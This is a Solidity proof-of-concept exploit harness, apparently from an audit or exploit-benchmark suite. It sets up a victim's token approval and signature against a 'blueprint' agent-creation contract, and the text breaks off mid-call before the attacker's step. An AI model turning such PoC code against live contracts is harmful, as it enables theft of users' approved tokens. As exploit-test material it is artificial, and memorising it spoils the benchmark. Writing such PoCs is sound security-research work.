// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9016_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_victim_extra_approval", 1);

        address victim = vm.addr(0xA11CE);
        address attacker = address(0xBEEF);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        string memory base64Proposal = "proposal";
        string memory serverURL = "app.crestal.network";
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, base64Proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(victim);
        bytes32 requestID = blueprint.createAgentWithTokenWithSig(
            projectId, base64Proposal, address(0), serverURL, address(mockToken),